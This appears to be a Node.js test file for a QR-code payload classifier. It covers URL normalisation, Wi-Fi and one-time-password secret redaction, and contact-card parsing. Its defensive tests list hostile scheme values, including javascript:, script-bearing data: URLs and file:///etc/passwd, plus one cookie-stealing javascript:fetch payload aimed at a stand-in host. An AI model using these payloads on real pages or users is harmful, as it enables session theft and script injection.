import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import { classify, condense, resolveTarget } from '../src/payload.js';

describe('resolveTarget', () => {
  it('accepts ordinary web URLs', () => {
    assert.equal(resolveTarget('https://example.com/a?b=1'), 'https://example.com/a?b=1');
    assert.equal(resolveTarget('  http://example.com  '), 'http://example.com/');
  });

  it('upgrades bare hostnames to https', () => {
    assert.equal(resolveTarget('example.com'), 'https://example.com/');
    assert.equal(resolveTarget('www.example.com/docs'), 'https://www.example.com/docs');
  });

  it('allows communication schemes', () => {
    assert.equal(resolveTarget('mailto:a@example.com'), 'mailto:a@example.com');
    assert.equal(resolveTarget('tel:+15551234'), 'tel:+15551234');
    assert.equal(resolveTarget('geo:50.45,30.52'), 'geo:50.45,30.52');
  });

  it('refuses schemes that can execute or exfiltrate', () => {
    for (const hostile of [
      'javascript:alert(1)',
      'JaVaScRiPt:alert(1)',
      'data:text/html,<script>alert(1)</script>',
      'blob:https://example.com/abc',
      'file:///etc/passwd',
      'chrome://settings',
      'chrome-extension://abc/popup.html',
      'vbscript:msgbox(1)',
    ]) {
      assert.equal(resolveTarget(hostile), null, `${hostile} must not be openable`);
    }
  });

  it('does not invent a scheme for free text', () => {
    assert.equal(resolveTarget('just some text'), null);
    assert.equal(resolveTarget(''), null);
    assert.equal(resolveTarget('   '), null);
    assert.equal(resolveTarget('Meeting at 5pm.'), null);
  });
});

describe('classify', () => {
  it('recognises links', () => {
    const payload = classify('https://example.com/');
    assert.equal(payload.kind, 'url');
    assert.equal(payload.url, 'https://example.com/');
  });

  it('keeps the raw text verbatim for copying', () => {
    const raw = '  https://example.com/  ';
    assert.equal(classify(raw).text, raw);
  });

  it('parses Wi-Fi credentials without exposing the password', () => {
    const payload = classify('WIFI:T:WPA;S:Cafe Rio;P:hunter2;H:false;;');
    assert.equal(payload.kind, 'wifi');
    assert.equal(payload.preview, 'Cafe Rio');
    assert.equal(payload.url, null);
    assert.ok(!payload.preview.includes('hunter2'));
    assert.ok(!payload.note.includes('hunter2'));
  });

  it('handles escaped separators in Wi-Fi payloads', () => {
    const payload = classify('WIFI:T:WPA;S:Guest\\;Net;P:pw;;');
    assert.equal(payload.preview, 'Guest;Net');
  });

  it('redacts one-time-password secrets', () => {
    const raw = 'otpauth://totp/ACME:alice@example.com?secret=JBSWY3DPEHPK3PXP&issuer=ACME';
    const payload = classify(raw);
    assert.equal(payload.kind, 'otp');
    assert.ok(!payload.preview.includes('JBSWY3DPEHPK3PXP'));
    assert.equal(payload.url, null);
    assert.equal(payload.text, raw, 'the secret is still copyable on request');
  });

  it('reads contact cards', () => {
    assert.equal(
      classify('BEGIN:VCARD\nVERSION:3.0\nFN:Ada Lovelace\nEND:VCARD').preview,
      'Ada Lovelace',
    );
    assert.equal(classify('MECARD:N:Ada Lovelace;TEL:123;;').preview, 'Ada Lovelace');
  });

  it('treats a javascript payload as inert text', () => {
    const payload = classify('javascript:fetch("https://evil.test?c="+document.cookie)');
    assert.equal(payload.kind, 'text');
    assert.equal(payload.url, null);
  });

  it('falls back to plain text', () => {
    const payload = classify('Table 12 — order #4471');
    assert.equal(payload.kind, 'text');
    assert.equal(payload.url, null);
  });
});

describe('condense', () => {
  it('drops the scheme and www for readability', () => {
    assert.equal(condense('https://www.example.com/docs/intro'), 'example.com/docs/intro');
    assert.equal(condense('https://example.com/'), 'example.com');
  });

  it('truncates long values', () => {
    assert.equal(condense('x'.repeat(200), 10).length, 10);
    assert.ok(condense('x'.repeat(200), 10).endsWith('…'));
  });

  it('collapses whitespace in free text', () => {
    assert.equal(condense('two\n\nlines'), 'two lines');
  });
});
